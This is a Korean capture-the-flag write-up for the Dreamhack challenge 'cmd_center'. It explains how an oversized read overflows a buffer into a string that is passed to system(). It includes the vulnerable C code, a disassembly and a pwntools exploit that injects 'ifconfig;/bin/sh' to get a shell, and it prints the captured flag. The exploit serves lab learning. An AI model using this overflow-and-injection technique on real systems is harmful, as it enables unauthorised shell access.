# cmd_center

| 항목 | 내용 |
| --- | --- |
| 플랫폼 | Dreamhack |
| 문제 링크 | [cmd_center](https://dreamhack.io/wargame/challenges/117) |
| 난이도 | B4 |

## 문제

IP를 확인할 필요가 없습니다! 혹시 다른 명령어는 못쓰나요?  
다른 명령어를 사용했다면 플래그를 획득하세요!

## 초기 분석

아래와 같이 cmd_center.c라는 코드가 주어졌다.

```c
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

void init() {
	setvbuf(stdin, 0, 2, 0);
	setvbuf(stdout, 0, 2, 0);
}

int main()
{

	char cmd_ip[256] = "ifconfig";
	int dummy;
	char center_name[24];

	init();

	printf("Center name: ");
	read(0, center_name, 100);


	if( !strncmp(cmd_ip, "ifconfig", 8)) {
		system(cmd_ip);
	}

	else {
		printf("Something is wrong!\n");
	}
	exit(0);
}
```

VM에 접속하면 다음과 같이 문자열을 입력받고 끝난다.

```bash
$ nc host3.dreamhack.games 17853
Center name: test
```

## 풀이 과정

코드 동작 과정이 다음과 같다.

- (1) `center_name` 에 100바이트 만큼 입력 받는다
- (2) `cmd_ip` 의 첫 8바이트가 "ifconfig" 인지 확인한다.
- (3) (2)를 만족하면 `cmd_ip` 를 `system`으로 실행, 만족하지 않으면 오류 메시지 출력 후 종료

따라서 `system`을 통해 명령을 실행하거나 쉘을 얻기 위해서는, `center_name`을 이용하여 `cmd_ip`를 `ifconfig;[명령]`으로 바꿔야한다.

여기서 `center_name` 크기가 24바이트 인데 100바이트를 입력받으므로, 만약 `cmd_ip`가 `center_name` 근처에 있다면, BOF를 통해 내용을 덮어쓸 수 있음을 떠올릴 수 있다 (SFP, RET를 덮어쓸 수도 있지만, 아래의 결과를 통해 덮어쓸 수 있는 공간이 크지 않아서 불가능하다).

gdb로 main을 disassemble 하면 다음과 같다.

```bash
pwndbg> disassemble main
Dump of assembler code for function main:
   0x00000000000008ad <+0>:     push   rbp
   0x00000000000008ae <+1>:     mov    rbp,rsp
   0x00000000000008b1 <+4>:     sub    rsp,0x130
   0x00000000000008b8 <+11>:    mov    rax,QWORD PTR fs:0x28
   0x00000000000008c1 <+20>:    mov    QWORD PTR [rbp-0x8],rax
   0x00000000000008c5 <+24>:    xor    eax,eax
   0x00000000000008c7 <+26>:    movabs rax,0x6769666e6f636669
   0x00000000000008d1 <+36>:    mov    edx,0x0
   0x00000000000008d6 <+41>:    mov    QWORD PTR [rbp-0x110],rax
   0x00000000000008dd <+48>:    mov    QWORD PTR [rbp-0x108],rdx
   0x00000000000008e4 <+55>:    lea    rdx,[rbp-0x100]
   0x00000000000008eb <+62>:    mov    eax,0x0
   0x00000000000008f0 <+67>:    mov    ecx,0x1e
   0x00000000000008f5 <+72>:    mov    rdi,rdx
   0x00000000000008f8 <+75>:    rep stos QWORD PTR es:[rdi],rax
   0x00000000000008fb <+78>:    mov    eax,0x0
   0x0000000000000900 <+83>:    call   0x86a <init>
   0x0000000000000905 <+88>:    lea    rdi,[rip+0xf8]        # 0xa04
   0x000000000000090c <+95>:    mov    eax,0x0
   0x0000000000000911 <+100>:   call   0x710 <printf@plt>
   0x0000000000000916 <+105>:   lea    rax,[rbp-0x130]
   0x000000000000091d <+112>:   mov    edx,0x64
   0x0000000000000922 <+117>:   mov    rsi,rax
   0x0000000000000925 <+120>:   mov    edi,0x0
   0x000000000000092a <+125>:   call   0x720 <read@plt>
   0x000000000000092f <+130>:   lea    rax,[rbp-0x110]
   0x0000000000000936 <+137>:   mov    edx,0x8
   0x000000000000093b <+142>:   lea    rsi,[rip+0xd0]        # 0xa12
   0x0000000000000942 <+149>:   mov    rdi,rax
   0x0000000000000945 <+152>:   call   0x6e0 <strncmp@plt>
   0x000000000000094a <+157>:   test   eax,eax
   0x000000000000094c <+159>:   jne    0x95f <main+178>
   0x000000000000094e <+161>:   lea    rax,[rbp-0x110]
   0x0000000000000955 <+168>:   mov    rdi,rax
   0x0000000000000958 <+171>:   call   0x700 <system@plt>
   0x000000000000095d <+176>:   jmp    0x96b <main+190>
   0x000000000000095f <+178>:   lea    rdi,[rip+0xb5]        # 0xa1b
   0x0000000000000966 <+185>:   call   0x6f0 <puts@plt>
   0x000000000000096b <+190>:   mov    edi,0x0
   0x0000000000000970 <+195>:   call   0x740 <exit@plt>
End of assembler dump.
```

`center_name`은 `[rbp-0x130]`, `cmd_ip`는 `[rbp-0x110]`이고, 0x20 만큰 아무 문자열로 채우고, 그 다음을 `ifconfig;/bin/sh`로 `cmd_ip`를 덮어쓰면 if문의 조건을 통과하고 `/bin/sh`도 실행하여 쉘을 획득할 수 있다.

```python
from pwn import *

# 로컬 환경
# p = process('./cmd_center')

# 원격 환경
p = remote("host3.dreamhack.games", 21895)

# 20바이트 버퍼 + 페이로드 전송
payload = b'A' * 0x20
payload += b'ifconfig;/bin/sh'

# Center name: 이후에 전송
p.sendlineafter(b'Center name: ', payload)

p.interactive()
```

위의 익스플로잇 코드를 실행하면 다음과 같은 결과를 얻을 수 있다.

```bash
$ python3 exploit.py 
[+] Opening connection to host3.dreamhack.games on port 21895: Done
[*] Switching to interactive mode
$ ls
cmd_center
flag
run.sh
$ pwd
/home/cmd_center
$ cat flag
DH{f4c11bf9ea5a1df24175ee4d11da0d16}
$  
```

따라서 정답은 **DH{f4c11bf9ea5a1df24175ee4d11da0d16}** 이다.